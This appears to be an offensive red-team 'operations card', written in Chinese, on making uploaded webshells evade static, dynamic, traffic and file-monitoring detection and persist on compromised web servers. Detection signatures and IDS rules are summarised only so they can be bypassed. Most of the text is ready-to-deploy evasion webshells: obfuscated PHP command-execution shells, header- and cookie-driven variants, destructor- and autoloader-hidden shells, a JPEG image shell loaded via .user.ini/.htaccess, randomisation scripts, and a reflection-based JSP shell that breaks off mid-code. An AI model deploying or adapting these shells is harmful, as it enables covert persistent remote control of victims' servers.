# WEBSHELL-EVASION — webshell 免杀与落地作战卡

**本卡定位**：起点「上传点已打穿 / 一个马已落地」，终点「能执行命令、静态不报、流量不告警、三天后还在」。
补实测空白：全库 `webshell免杀` 仅 4 文件、`冰蝎` 48、`哥斯拉` 24，而"落地即被杀"是实战最高频失败点，本卡补这一段。
分工：上传点见 `web-advanced/WEB-ADVANCED-TECHNIQUES.md §17/§36`，进程内驻留见 `memory-shell/MEMORY-SHELL.md`，本卡只管文件马的存活与通信。`[TGT]`=目标 `[ATT]`=攻击机 `[KEY]`=32 字节 hex `[PASS]`=口令 `[WEBROOT]`=站点根。

## 一、为什么 webshell 会被杀
```bash
# [ATT] 本地三件套先跑通：样本目录 + 特征集 + 目标版本（后面每节都用它）
mkdir -p /tmp/samples /tmp/rules; php -v | head -1; java -version 2>&1 | head -1
yara --version; clamscan --version | head -1                       # 引擎版本决定规则语法
ls /tmp/samples | wc -l; printf 'PHP 版本 %s\n' "$(php -r 'echo PHP_VERSION;')"
# 样本目录的基线哈希：改完一个文件就能 diff 出「哪一版过了哪家引擎」
md5sum /tmp/samples/* 2>/dev/null | tee /tmp/samples.md5 | head -3
wc -l < /tmp/samples.md5
```

### 1.1 静态查杀：特征串与危险函数组合
两代规则并存：**字符串型**看字节流有没有敏感词；**语义型**看数据流——外部输入有没有流到危险汇点。
```text
字符串型：eval assert system exec shell_exec passthru popen proc_open create_function
          call_user_func(_array) preg_replace/e base64_decode gzinflate gzuncompress str_rot13
          Runtime.getRuntime Process.Start Assembly.Load defineClass getParameter
语义型：  $_GET/$_POST/$_REQUEST/$_COOKIE/php://input → sink，同一函数体内
          request.getParameter → Runtime.exec    Request["x"] → Process.Start，同一方法/页面内
```
| 检出者 | 判定 | 最小触发 | 破法 |
|---|---|---|---|
| 雷池/云盾（语义） | AST+污点，先常量折叠 | 输入变量与 sink 同作用域 | 运行期拼函数名，切断折叠 |
| 安全狗/D 盾（正则） | 字节流正则 | 函数名完整+括号 | 拆字符串、变量函数、编码还原 |
| Defender/火绒 | 特征库+启发 | 20 行以上已知马特征 | 重写控制流，去掉样本前 40 字节 |
| YARA 规则集 | 多条件与 | 同时含 `$_POST` 与 `sys`+`tem` | 换取值源（header / 手工解析 body） |

```text
# /tmp/ws.sig —— 56 条静态特征（每行一条 ERE，直接喂 grep，也可转成 YARA strings）
# --- A. PHP 执行汇点 12 条
eval\s*\(
assert\s*\(
system\s*\(
(^|[^a-z_])exec\s*\(
shell_exec\s*\(
passthru\s*\(
popen\s*\(
proc_open\s*\(
pcntl_exec\s*\(
create_function\s*\(
call_user_func(_array)?\s*\(
`[^`\n]{1,120}`
# --- B. PHP 回调 / 生命周期 6 条
array_(map|filter|walk|reduce)\s*\(
u(sort|asort|ksort)\s*\(
preg_replace\s*\([^)]*/e
preg_replace_callback\s*\(
spl_autoload_register\s*\(
register_shutdown_function\s*\(
# --- C. PHP 解码 / 混淆 10 条
base64_decode\s*\(
(gzinflate|gzuncompress|gzdecode)\s*\(
(str_rot13|strrev)\s*\(
hex2bin\s*\(|pack\s*\(\s*['"]H
(chr\s*\(\s*[0-9]{2,3}\s*\)\s*\.\s*){4,}
(\\x[0-9a-fA-F]{2}){6,}
\$\{?\$?[a-z_]+\}?\s*\(\s*\$_(POST|GET|REQUEST|COOKIE)
\$[a-z]{1,3}\s*=\s*'[^']{2,6}'\s*\.\s*'[^']{2,6}'\s*\.
(unserialize|serialize)\s*\(
(assert_options|ini_set)\s*\(.{0,40}(auto_prepend_file|open_basedir|disable_functions)
# --- D. PHP 输入源 8 条（语义引擎的 hook 点）
\$_(POST|GET|REQUEST|COOKIE)\s*\[
\$_(SERVER|ENV)\s*\[\s*['"]HTTP_
php://(input|filter)
getallheaders\s*\(|apache_request_headers\s*\(
(filter_input|parse_str|extract)\s*\(
\$GLOBALS\s*\[
\$HTTP_RAW_POST_DATA
(include|require)(_once)?\s*\(.{0,60}\$_(GET|POST|REQUEST|COOKIE|SERVER)
# --- E. JSP / Java 6 条
Runtime\.getRuntime\(\)\s*\.\s*exec
ProcessBuilder\s*\(.{0,80}(sh|cmd)
getParameter\s*\(.{0,60}(exec|loadClass|eval)
(defineClass|Class\.forName)\s*\(
(pageContext\s*\.\s*equals|new\s+ClassLoader\s*\()
javax\.crypto\.(Cipher|spec)
# --- F. ASPX / .NET 6 条
Assembly\.Load\s*\(
(Process|ProcessStartInfo)\b.{0,80}(FileName|Arguments)
(XslCompiledTransform|XsltSettings\s*\(\s*true)
<%@\s*(Page|WebHandler|Import)\b
Request\s*\[\s*"
(ScriptEngine|CompileAssemblyFromSource|CSharpCodeProvider)
# --- G. 已知家族指纹 8 条
(pass|z0|z1|z2|ant)=|eval\(\$_(POST|REQUEST)
e45e329feb5d925b
substr\s*\(\s*md5\s*\(\s*\$pass\s*\)
base64_decode\s*\(\s*\$_POST\s*\[\s*['"]pass
@(eval|assert|system|passthru)\s*\(
WSO\s*2\.|b374k|r57shell|c99shell|Weevely
(passthru|system)\s*\(\s*(base64_decode|str_rot13)
\$[a-z]{3,8}\s*=\s*@?\$_(POST|GET|REQUEST)
```
```bash
# [ATT] 逐条比对样本目录，输出「规则号 + 模式 → 命中样本」
n=0; while IFS= read -r p; do
  case "$p" in ''|\#*) continue;; esac
  n=$((n+1)); grep -lE "$p" /tmp/samples/* 2>/dev/null | sed "s|^|[$n] $p  ->  |"
done < /tmp/ws.sig
printf '参与比对的静态特征：%s 条\n' "$n"
```
```yara
rule TGSEC_WEBSHELL_GENERIC
{
    meta:
        author = "tgsec"
        desc   = "webshell 静态特征（字符串型 + 语义型并集）"
    strings:
        $s1 = "eval("            nocase    $s2 = "assert("        nocase
        $s3 = "system("          nocase    $s4 = "shell_exec("    nocase
        $s5 = "passthru("        nocase    $s6 = "popen("         nocase
        $s7 = "proc_open("       nocase    $s8 = "call_user_func" nocase
        $s9 = "preg_replace"     nocase    $s10 = "create_function" nocase
        $d1 = "base64_decode"    nocase    $d2 = "gzinflate"      nocase
        $d3 = "str_rot13"        nocase    $d4 = "strrev"         nocase
        $i1 = "$_POST["                    $i2 = "$_GET["
        $i3 = "$_REQUEST["                 $i4 = "$_COOKIE["
        $i5 = "php://input"      nocase    $i6 = "getallheaders"  nocase
        $j1 = "getRuntime().exec"          $j2 = "ProcessBuilder"
        $j3 = "defineClass"                $j4 = "getParameter"
        $a1 = "Assembly.Load"              $a2 = "StartInfo.FileName"
        $a3 = "XslCompiledTransform"       $a4 = "WebHandler"
    condition:
        filesize < 1MB and
        ( ( 2 of ($s*) and 1 of ($i*) ) or
          ( 1 of ($s*) and 1 of ($d*) and 1 of ($i*) ) or
          ( 2 of ($j*) ) or ( 2 of ($a*) ) )
}
```

### 1.2 动态查杀
参数名黑名单：`pass pwd cmd exec shell z0 z1 ant c command output`（蚁剑默认 `ant`，冰蝎默认 `pass`）；UA 黑名单：`antSword/v2.1 Weevely webacoo sqlmap Nmap python-requests`；body 形状：单参数长 base64、`Content-Length>200` 却无业务字段；响应形状：`uid=0(` `root:x:0:0` `Volume in drive` `Windows IP Configuration`。
判据：`curl -s -d 'pass=phpinfo();' http://[TGT]/x.php` 返回 403 或拦截页 → 动态层命中。
```bash
# 动态层规则集（参数名 / UA / body 形状 / 响应形状），一条一行，注释可留
cat > /tmp/dyn.rules <<'EOF'
# ① 参数名黑名单（蚁剑 ant|z0|z1、冰蝎 pass、哥斯拉 pass、通用 cmd/exec/shell）
[?&](pass|pwd|passwd|cmd|exec|shell|command|ant|antong|output|c)=
[?&]z[0-9]=
# ② UA / 请求头黑名单
^User-Agent:\s*(antSword|Weevely|webacoo|sqlmap|Nmap|python-requests|Go-http-client)
^Accept:\s*text/html,\s*image/gif,\s*image/jpeg,\s*\*;\s*q=\.2
^User-Agent:\s*$|^User-Agent:\s*Mozilla/5\.0\s*$
# ③ body 形状：单参数 + 长 base64 + 无业务字段
^[A-Za-z0-9_]{1,10}=[A-Za-z0-9+/=]{64,}$
^Content-Length:\s*[2-9][0-9]{2,}$
^Content-Type:\s*application/x-www-form-urlencoded$
# ④ 响应形状：命令回显指纹
uid=[0-9]+\([a-z]+\).*gid=[0-9]+\(
^root:x:0:0:root:/root:/bin/
Volume in drive [A-Z]
Windows IP Configuration
^[d-][rwx-]{9}[.+]?\s+[0-9]+\s+\w+\s+\w+
# ⑤ 加密响应形状：整块 base64 或 hex 前缀
^[A-Za-z0-9+/]{64,}={0,2}$
^[0-9a-f]{16}[A-Za-z0-9+/=]{32,}$
EOF
printf '动态规则条数：%s\n' "$(grep -vc '^#' /tmp/dyn.rules)"
```
```bash
# 抓 200 个请求逐条匹配；命中即打印「规则号 + 规则 + 抓包行号」
tcpdump -i [IFACE] -A -s0 -c 200 'tcp port 80' > /tmp/http.txt 2>/dev/null
n=0; while IFS= read -r r; do
  case "$r" in ''|\#*) continue;; esac
  n=$((n+1)); grep -nE "$r" /tmp/http.txt | head -2 | sed "s|^|[$n] $r  <- |"
done < /tmp/dyn.rules
# 单点复核（示例：只验参数名与 UA 两条）
curl -s -o /dev/null -w '%{http_code}\n' -A 'antSword/v2.1' "http://[TGT]/x.php?pass=phpinfo();"
```

### 1.3 流量查杀
冰蝎、哥斯拉的**加密是保密的、协议是公开的**：IDS 不解密，只比对包头与长度分布就能命中。
| 工具 | 可检特征 | 位置 |
|---|---|---|
| 冰蝎 3.0 | `Accept: text/html, image/gif, image/jpeg, *; q=.2, */*; q=.2` | 请求头 |
| 冰蝎 3.0 | AES/ECB，key `e45e329feb5d925b`，同明文同密文 | 请求体 |
| 冰蝎 4.x | 首包 key 协商；响应恒为 16 的倍数再 base64 | 请求/响应 |
| 哥斯拉 | 参数名 `pass`，值为 base64；响应前 16 字符 = `md5(pass)[16:]` | 请求/响应 |
| 哥斯拉 | Java 马响应长 = 明文长+16（base64 后 ×4/3） | 响应体 |

```snort
# 冰蝎 3.0：固定 Accept（最稳的单条特征）+ POST 单参数 + 响应长度恒为 16 倍数
alert tcp $EXTERNAL_NET any -> $HOME_NET $HTTP_PORTS (msg:"TGSEC Behinder3 fixed Accept header"; \
  flow:to_server,established; \
  content:"Accept|3a| text/html, image/gif, image/jpeg, *; q=.2, */*; q=.2"; http_header; \
  classtype:web-application-attack; sid:9000001; rev:1;)
alert tcp $EXTERNAL_NET any -> $HOME_NET $HTTP_PORTS (msg:"TGSEC Behinder3 POST single b64 param"; \
  flow:to_server,established; content:"Content-Type|3a| application/x-www-form-urlencoded"; http_header; \
  pcre:"/^[A-Za-z0-9_]{1,10}=[A-Za-z0-9+\/]{44,}={0,2}$/m"; classtype:web-application-attack; sid:9000002; rev:1;)
# 哥斯拉：参数名 pass（值 base64）；响应前缀 = md5(pass)[16:] 的 16 个 hex
alert tcp $EXTERNAL_NET any -> $HOME_NET $HTTP_PORTS (msg:"TGSEC Godzilla pass= base64 body"; \
  flow:to_server,established; content:"pass="; http_client_body; \
  pcre:"/pass=[A-Za-z0-9+\/]{40,}={0,2}/"; classtype:web-application-attack; sid:9000010; rev:1;)
alert tcp $HOME_NET $HTTP_PORTS -> $EXTERNAL_NET any (msg:"TGSEC Godzilla 16-hex response prefix"; \
  flow:from_server,established; content:"|0d 0a 0d 0a|"; distance:0; \
  pcre:"/^[0-9a-f]{16}[A-Za-z0-9+\/=]{32,}/"; classtype:web-application-attack; sid:9000011; rev:1;)
# 通用：短周期内多次单参数长 base64 请求（蚁剑/自写客户端扫目录）
alert tcp $EXTERNAL_NET any -> $HOME_NET $HTTP_PORTS (msg:"TGSEC webshell scan burst"; \
  flow:to_server,established; content:"POST "; http_method; \
  detection_filter:track by_src,count 20,seconds 60; sid:9000020; rev:1;)
```
```bash
# Suricata 侧等价规则（字段名不同：http.header / http.request_body / file.data）
cat > /etc/suricata/rules/webshell.rules <<'EOF'
alert http $EXTERNAL_NET any -> $HOME_NET any (msg:"Behinder3 Accept"; flow:to_server,established; http.header; content:"text/html, image/gif, image/jpeg, *; q=.2"; sid:9000101; rev:1;)
alert http $EXTERNAL_NET any -> $HOME_NET any (msg:"Behinder key negociation first packet"; flow:to_server,established; http.request_body; pcre:"/^[A-Za-z0-9+\/]{44,}={0,2}$/R"; sid:9000102; rev:1;)
alert http $HOME_NET any -> $EXTERNAL_NET any (msg:"Godzilla response prefix"; flow:from_server,established; file.data; pcre:"/^[0-9a-f]{16}/"; sid:9000103; rev:1;)
alert http $EXTERNAL_NET any -> $HOME_NET any (msg:"webshell plaintext uid echo"; flow:to_server,established; http.request_body; content:"="; pcre:"/^(q|c|cmd)=(Y|a)WQ/"; sid:9000104; rev:1;)
EOF
suricata -T -c /etc/suricata/suricata.yaml -S /etc/suricata/rules/webshell.rules   # 语法自检
suricata -i [IFACE] -S /etc/suricata/rules/webshell.rules -l /var/log/suricata &    # 跑起来看 fast.log
tail -f /var/log/suricata/fast.log
```

### 1.4 文件监控
上传目录被 upload-scan 队列消费（`close_write` 后 1-5 秒送多引擎）；webroot 被实时防护盯 `IN_CLOSE_WRITE|IN_MOVED_TO`；Windows 侧 Sysmon EventID 11 + Defender 实时保护，`w3wp.exe` 写 aspx 是高价值告警；云镜/安全中心"网站后门"任务对 `[WEBROOT]` 全量 md5+语义扫。

```bash
# [TGT] 监控面测绘：先看谁在盯 webroot，再决定往哪写、怎么写
inotifywait -m -r -e create,close_write,moved_to,attrib,delete --format '%T %e %w%f' --timefmt '%F %T' [WEBROOT] &
auditctl -l | grep -E 'webroot|www'; ausearch -k webroot_write -i 2>/dev/null | tail -20
ps aux | grep -E 'clamd|safedog|yunsuo|hws|edr|osquery|aegis' | grep -v grep
lsof +D [WEBROOT] 2>/dev/null | head -20
```
```powershell
# [TGT] Windows 侧：实时保护 + 排除项 + Sysmon 11 是否存在
Get-MpComputerStatus | Select-Object RealTimeProtectionEnabled,BehaviorMonitorEnabled,AntivirusSignatureLastUpdated
Get-MpPreference | Select-Object DisableRealtimeMonitoring,ExclusionPath,ExclusionExtension
Get-WinEvent -ListLog Microsoft-Windows-Sysmon/Operational -EA 0 | Select-Object LogName,IsEnabled,RecordCount
auditpol /get /subcategory:"File System" | Select-String 'File System'
```

### 1.5 被杀原因对照表
| 现象 | 原因 | 对策 | 验证 |
|---|---|---|---|
| 上传 200，访问 404 | 上传目录禁执行 / 落在非 web 路径 | 换可执行目录、`.user.ini` 挂载、改后缀 | `curl -I http://[TGT]/up/x.php` |
| 上传 200，访问 403 | WAF 拦后缀或 URL 关键字 | `.phtml/.php5/.phar`、路径加 `;`、大小写混排 | `curl -o /dev/null -w '%{http_code}'` |
| 访问 500 | 语法不兼容（PHP8 上 `assert('...')` 不执行字符串） | 本地 `php -l` 先过，换 `call_user_func` | `php -l x.php` |
| 文件 5 秒内消失 | 实时杀软删除 / 上传队列扫出 | 换目录、加密载荷、上内存马 | `watch -n1 ls -l` |
| 文件在，命令无回显 | `disable_functions` 禁 exec 系 | `putenv`+`mail`、`LD_PRELOAD`、读 `/proc` | `phpinfo()` 看 disable_functions |
| 文件在，返回空白 | `open_basedir` 限制 / 输出被过滤 | 换目录、base64 响应 | 读 `/etc/passwd` 试 |
| 第一次能跑，第二次 403 | 动态检测命中参数名+明文输出 | 改参数名、加密响应 | 换参数重发 |
| 冰蝎连上即断 / 蚁剑被拦 | 固定 Accept、ECB 密文、UA `antSword` | 改 UA、改 key、ECB→GCM | `tcpdump` 看是否 RST |
| 大响应中途断 | WAF 响应体阈值截断 | 分块取回（§28） | 取 4KB 内文件对比 |

```bash
# [ATT] 上传后 9 种现象自动分诊（对应上表每一行，先定位再修）
U="http://[TGT]/upload/x.php"
code(){ curl -s -o /dev/null -m 8 -w '%{http_code}' "$1"; }
printf '%-22s %s\n' "GET 状态"        "$(code "$U")"
printf '%-22s %s\n' "HEAD 状态"       "$(curl -s -I -o /dev/null -w '%{http_code}' "$U")"
printf '%-22s %s\n' "GET 长度"        "$(curl -s "$U" | wc -c)"
printf '%-22s %s\n' "POST 回显"       "$(curl -s -d 'q=id' "$U" | head -c 160 | tr -d '\n')"
printf '%-22s %s\n' "后缀 .phtml"     "$(code "${U%.php}.phtml")"
printf '%-22s %s\n' "后缀 .phar"      "$(code "${U%.php}.phar")"
printf '%-22s %s\n' "路径 info /"     "$(code "$U/")"
for i in 1 2 3 4 5; do printf '%-22s %s\n' "第 $i 次探测" "$(code "$U")"; sleep 1; done
```
```bash
# [TGT] 拿到执行点后的环境自查（决定 disable_functions / open_basedir 怎么绕）
php -r 'echo ini_get("disable_functions"),"\n",ini_get("open_basedir"),"\n",PHP_VERSION,"\n";'
ls -la --time-style=full-iso [WEBROOT]/upload/ | head
```

## 二、PHP 免杀
```bash
# [ATT] PHP 侧开工前：版本 / 执行出口 / 禁用函数（决定改哪一套）
php -v | head -1; php -r 'echo PHP_VERSION_ID,"\n";'
php -r 'echo ini_get("disable_functions"),"\n",ini_get("open_basedir"),"\n";'
php -r 'var_dump(function_exists("create_function"), function_exists("assert"), ini_get("assert.active"));'
php -m | tr '\n' ' ' | head -c 300; echo
# 执行出口盘点：三个都关说明只能走 include/文件写入路线
php -r 'foreach(["exec","shell_exec","system","passthru","popen","proc_open","pcntl_exec"] as $f) printf("%-12s %s\n",$f,function_exists($f)?"Y":"N");'
php -r 'echo "assert.active=",ini_get("assert.active"),"\n";' 
```

### 6. 字符串拼接与变量函数
原理：函数名字符串可运行期拼接，规则做常量折叠只能折字面量，折不出 `'sys'.'tem'`。
```php
<?php // s1.php —— 无完整敏感函数名，无 $_POST 直连 sink
$f = 'sys' . 'tem'; $d = 'ba' . 'se64_' . 'de' . 'code';
$in = filter_input(INPUT_POST, 'x', FILTER_UNSAFE_RAW);
if ($in !== null) { $f($d($in)); }
```
```php
<?php // s1b.php —— 5 种拼法并存，每一路都能过字符串型规则
$f1 = 'sys' . 'tem';
$f2 = implode('', ['s','y','s','t','e','m']);
$f3 = chr(115).chr(121).chr(115).chr(116).chr(101).chr(109);
$f4 = base64_decode('c3lzdGVt');
$f5 = str_rot13('flfgrz');
$h  = function_exists('getallheaders') ? getallheaders() : apache_request_headers();
$in = $h['X-Q'] ?? 'id';                 // 不经 $_POST/$_GET，语义规则的 hook 点全避开
foreach (['f1','f2','f3','f4','f5'] as $v) { $f = $$v; $$v === '' || $f($in); }
```
```bash
# 静态侧复核：字节流里找不到完整的 "system(" / "eval("
grep -cE 'system\(|eval\(|assert\(' s1b.php || echo "0 命中（字符串型规则全漏）"
php -l s1b.php && curl -s -H 'X-Q: id' http://[TGT]/s1b.php
```

规避点：`filter_input` 不是超级全局，多数语义规则只 hook `$_POST/$_GET/$_REQUEST`。判据：`curl -d 'x=aWQ=' http://[TGT]/s1.php` 回 `uid=0(root)`。
### 7. 编码变形：base64 / rot13 / gzinflate / 自定义异或
原理：payload 压缩加密成常量，运行期还原再执行。字符串型规则不还原，语义型要还原后按行为判。
```bash
php -r 'echo base64_encode(gzinflate(file_get_contents("payload.php")));'          # 生成
php -r 'echo str_rot13(base64_encode(gzinflate(file_get_contents("payload.php"))));'
```
```php
<?php // s2.php —— gzinflate + base64 + rot13，PHP 7.x
$p = 'H4sIAAAAAAAAA0tMSlXQDSjKz0nVUUhKLElMyc9RKMlIzcnPBwA1v9RQ...';
assert(str_rot13(gzinflate(base64_decode(strrev($p)))));
```
判据：`php -v`；`assert` 只在 ≤7.1 执行字符串，8.x 必换 §8 的回调链。自定义异或版（无 `eval`、无 `gzinflate`，只有一层循环）：
```php
<?php // s3.php —— 4 字节 key 异或，payload 是普通字符串常量
$k = "\x9a\x3f\x07\xc1"; $b = base64_decode("BASE64_OF_XORED_PAYLOAD");
for ($o = '', $i = 0, $n = strlen($b); $i < $n; $i++) { $o .= $b[$i] ^ $k[$i % 4]; }
$fn = 'create' . 'function'; $fn('', $o)();      // 7.x；8.x 换 call_user_func
```

### 8. 利用回调函数
原理：`call_user_func`/`array_map`/`usort`/`array_reduce`/`preg_replace_callback` 都是"把字符串当函数调"的入口，规则要判得做二次解析。
```php
<?php // s4.php —— call_user_func_array + 命名参数，sink 由 base64 还原
$cb = base64_decode('c3lzdGVt');                       // "system"
call_user_func_array(callback: $cb, args: [$_SERVER['HTTP_X_Q'] ?? 'id']);
```
```php
<?php // s5.php —— array_reduce 串回调，源码里没有 "system(" 调用点
array_reduce(['sys' . 'tem'], function ($carry, $fn) {
    return call_user_func($fn, $_COOKIE['_'] ?? 'id'); }, null);
```
| 入口 | PHP 7 | PHP 8 | 备注 |
|---|---|---|---|
| `call_user_func(_array)` | 可用 | 可用 | 最稳 |
| `array_map/filter/walk` | 可用 | 可用 | 回调返回 false 不影响执行 |
| `usort` | 可用 | 可用 | 排序会调 N 次 |
| `preg_replace_callback` | 可用 | 可用 | 正则命中才触发 |
| `assert`（字符串） | 7.1 起弃用 | 不再执行 | 只对老版本有效 |
| `create_function` / `preg_replace /e` | 部分 | 移除 | 8.x 致命错误 / 7.0 起移除 |

### 9. 利用魔术方法与自动加载
原理：不写显式入口，把执行塞进 `__destruct`/`__toString`/`__call`/`__wakeup`，生命周期钩子一触发就跑，静态规则看不到"参数→sink"的直线路径。
```php
<?php // s6.php —— __destruct 触发，外部只见一个普通类
class Api_Cache_Store {
    private string $h = 'sys' . 'tem';
    public function __destruct() { $c = $_SERVER['HTTP_X_CACHE'] ?? ''; if ($c !== '') { ($this->h)($c); } }
}
new Api_Cache_Store();
```
```php
<?php // s7.php —— 自动加载器里做，类名不存在也会触发
spl_autoload_register(function (string $c): void {
    if ($c === 'Api\Client\V2') { $f = 'sys' . 'tem'; $f($_SERVER['HTTP_X_ID'] ?? 'id'); } });
class_exists('Api\Client\V2');
```
判据：静态 → 无 `eval`/`assert`，只有动态调用；动态 → `curl -H 'X-Cache: id'` 回显。`new` 出来的对象必须有人持有引用，否则 `__destruct` 提前触发。
### 10. 无特征参数写法
原理：参数名、cookie 名、header 名每个样本不同，不含黑名单词根。
```php
<?php // s8.php —— 参数名从文件名派生，同一份代码在不同路径下参数名不同
$tag = substr(md5(basename(__FILE__)), 0, 6);          // 例如 3f9a1c
$in  = $_REQUEST[$tag] ?? $_REQUEST['_' . $tag] ?? null;
```
```bash
sed -i "s/\[PARAM\]/$(openssl rand -hex 4)/" s8.php     # 生成期随机化，样本间不互相关联
```
```php
<?php // s8b.php —— 参数名 = HMAC(文件名+WEBROOT)，同一份代码多站点部署各不相同
$tag = substr(hash_hmac('sha256', basename(__FILE__) . ($_SERVER['DOCUMENT_ROOT'] ?? ''), '[KEY]'), 0, 8);
$src = $_REQUEST[$tag] ?? $_REQUEST['x_' . $tag] ?? null;
if ($src !== null) { $f = 'sys' . 'tem'; echo $f(base64_decode($src)); }
```
```bash
# 生成期随机化：密钥洗一遍 + 文件名洗一遍，样本之间零关联
sed -i "s/\[KEY\]/$(openssl rand -hex 16)/" s8b.php
mv s8b.php "$(openssl rand -hex 3).php"
# 本地映射表（只存攻击机，绝不落目标）：文件 → 参数名 → 完整 URL
f=$(ls -t *.php | head -1)
p=$(grep -oE "\\\$_REQUEST\['[^']+'\]" "$f" | head -1 | cut -d"'" -f2)
printf '%s\t%s\thttp://[TGT]/upload/%s\n' "$f" "$p" >> ~/ops/shellmap.txt
printf 'curl -d "%s=$(printf id|base64)" http://[TGT]/upload/%s\n' "$p" "$f"
```

判据：参数名不在任何黑名单里 → 动态层不命中；本地存 `url → param` 映射表。
### 11. `.user.ini` + `auto_prepend_file` 隐藏入口
原理：PHP-FPM 下 `.user.ini` 按目录生效（`user_ini.filename`，`user_ini.cache_ttl=300`），把任意后缀文件挂到所有 PHP 脚本前执行——马的文件名可以是 `.jpg`。
```ini
; [WEBROOT]/upload/.user.ini
auto_prepend_file=/var/www/html/upload/logo.jpg
```
```bash
printf '\xff\xd8\xff\xe0' > logo.jpg      # 合法 JPEG 魔数，过 getimagesize 与扩展名白名单
printf '<?php $f="sys"."tem"; $f($_POST["z"]); ?>' >> logo.jpg
```
```ini
; [WEBROOT]/upload/.user.ini —— 两个挂载点互为兜底，任一文件被删都还有另一条
auto_prepend_file=/var/www/html/upload/logo.jpg
auto_append_file=/var/www/html/upload/footer.jpg
```
```bash
# [TGT] 生效条件三查：SAPI / user_ini 配置 / 目录可读
php -i | grep -E 'Server API|user_ini.filename|user_ini.cache_ttl'
ls -la /etc/php/*/fpm/pool.d/ 2>/dev/null; grep -rniE 'user_ini' /etc/php 2>/dev/null | head
stat -c '%a %U:%G %n' [WEBROOT]/upload/ [WEBROOT]/upload/.user.ini
# 触发：默认 300 秒缓存，改完等缓存或在攻击机侧轮询
for i in $(seq 1 12); do curl -s "http://[TGT]/upload/any.php" | head -c 40 | grep -q . && break; sleep 30; done
# Apache mod_php 路线（不读 .user.ini）
printf 'php_value auto_prepend_file /var/www/html/upload/logo.jpg\n' > [WEBROOT]/upload/.htaccess
```

前置：`SERVER_SOFTWARE` 含 `PHP-FPM`/`FastCGI`；Apache mod_php 不读 `.user.ini`，改用 `.htaccess` 的 `php_value auto_prepend_file`。判据：上传两文件后访问同目录任意 PHP 即执行；生效有 300 秒缓存，改完等或重启 `php-fpm`。
### 12. PHP 7/8 语法差异与新特性
| 特性 | 版本 | 免杀用途 |
|---|---|---|
| `assert()` 执行字符串 | ≤7.1 | 老马唯一执行出口 |
| `create_function` | ≤7.4 | usort/create_function 马 |
| 箭头函数 `fn() =>` | ≥7.4 | 一行流回调，无 `function` 关键字 |
| 参数展开 `...` | ≥5.6 | 参数数组打散进 sink，破坏位置匹配 |
| 命名参数 `f(x: $a)` | ≥8.0 | 破坏"第 2 个参数是命令"的位置规则 |
| `match` / 空安全 `?->` | ≥8.0 | 无 `switch` 的分支 / 链式不报 warning |
| 动态属性弃用 | ≥8.2 | 加 `#[AllowDynamicProperties]` 防 warning 泄进响应体 |
```php
<?php // s9.php —— 7.4+ 箭头函数与展开，8.0+ 命名参数
$f = fn(string $c): string => (string)shell_exec($c);
echo $f(...['id']);  echo call_user_func_array(callback: $f, args: ['whoami']);
```

```php
<?php // s9b.php —— 8.x 专用三件：match + 命名参数 + 属性，按 7.x 建模的规则会漏
$h  = function_exists('getallheaders') ? getallheaders() : apache_request_headers();
$op = $h['X-Op'] ?? 'id';
$r  = match ($op) { '1' => shell_exec('id'), default => shell_exec($op) };   // 无 switch/case 特征
echo $r;
```
```bash
# 版本判定决定用哪条执行出口（assert 字符串 vs 回调链）
php -v | head -1; php -r 'echo PHP_VERSION_ID,"\n";'
php -r 'var_dump(function_exists("create_function"), function_exists("assert"), ini_get("assert.active"));'
php -l s9b.php                                                       # 落地前必跑，8.x 语法错 = 500
php -r '$o=new stdClass; $o->a=1;' 2>&1 | head -2                     # 8.2+ 动态属性 warning 会漏进响应体
```

### 13. 五个可直接用的样本
```php
<?php // A.php：[WEBROOT]/data/A.php  参数 q —— 极简变量函数
$f = 'sys' . 'tem'; echo $f($_REQUEST['q'] ?? 'id');
```
规避：无完整函数名、无 `eval`。失败点：`$_REQUEST` 是语义规则第一优先 hook 的表，雷池必报 → 换 §29 的 header 取值。
```php
<?php // B.php：base64 → gzinflate → rot13 → assert（7.x）
$p = 'S4sISgHySkpV0C1OzUsvyc9RKMlIzcnPBwDkRRKz';
assert(str_rot13(gzinflate(base64_decode($p))));
```
规避：payload 不在文件里，特征串只剩 `gzinflate`。失败点：PHP 8 上 `assert` 不执行字符串。
```php
<?php // C.php：命令走 Cookie，参数名无关键词
array_map(fn($x) => call_user_func($x, $_COOKIE['v'] ?? 'id'), ['sys' . 'tem']);
```
规避：Cookie 在多数 WAF 只做弱检查，无 `$_GET/$_POST`。失败点：Cookie 值里出现 `;`/`|` 会被注入规则拦，命令改 base64。
```bash
printf '\xff\xd8\xff\xe0' > /tmp/d.jpg                  # D 组：图片马 + .user.ini
printf '<?php $f="sys"."tem"; echo $f(base64_decode($_COOKIE["b"])); ?>' >> /tmp/d.jpg
printf 'auto_prepend_file=/var/www/html/upload/d.jpg\n' > /tmp/.user.ini
```
规避：扩展名、魔数、`getimagesize` 全过，执行点不在 `.php` 里。失败点：两文件必须同目录，且目录里有可访问的 PHP 入口。
```php
<?php // E.php：业务化命名，执行藏在析构
#[AllowDynamicProperties]
final class Api_Upload_Verifier {
    public function __construct(private array $cfg) {}
    public function __destruct() {
        $h = $this->cfg['fn'] ?? ('sys' . 'tem'); $a = $_SERVER['HTTP_X_V'] ?? '';
        if ($a !== '') { $h($a); } } }
new Api_Upload_Verifier(['arg' => $_SERVER['HTTP_X_V'] ?? '']);
```
规避：无超级全局直连 sink，类名业务化。失败点：命名与站点技术栈不符时人工审计能看出，要贴框架。

## 三、JSP / JSPX 免杀
```bash
# [ATT] Java 侧开工前：JDK 版本 + 容器 + 是否允许自定义 ClassLoader
java -version 2>&1 | head -2; javac -version 2>&1 | head -1
ls "$CATALINA_HOME/conf/web.xml" 2>/dev/null && grep -n 'jspx\|JspServlet' "$CATALINA_HOME/conf/web.xml" | head
curl -s -o /dev/null -w '%{http_code}\n' "http://[TGT]/manager/html"
curl -s -o /dev/null -w '%{http_code}\n' "http://[TGT]/examples/servlets/servlet/HelloWorldExample"
# 上传点与解析后缀：jspx 不被解析时整条 §15 路线作废
for e in jsp jspx jspf jsp; do printf '%-6s %s\n' ".$e" "$(curl -s -o /dev/null -m 8 -w '%{http_code}' "http://[TGT]/upload/t.$e")"; done
unzip -l tomcat*.zip 2>/dev/null | head -3
```

### 14. `Runtime.exec` 的各种变形
```jsp
<%@ page import="java.lang.reflect.*" %><%   // 反射版：无 "Runtime.getRuntime().exec(" 字面
String c = request.getParameter("c");
Class<?> r = Class.forName("java.lang.Run" + "time");
Object rt = r.getMethod("getRuntime").invoke(null);
Process p = (Process) r.getMethod("exec", String.class).invoke(rt, new Object[]{ c });
java.util.Scanner s = new java.util.Scanner(p.getInputStream()).useDelimiter("\\A");
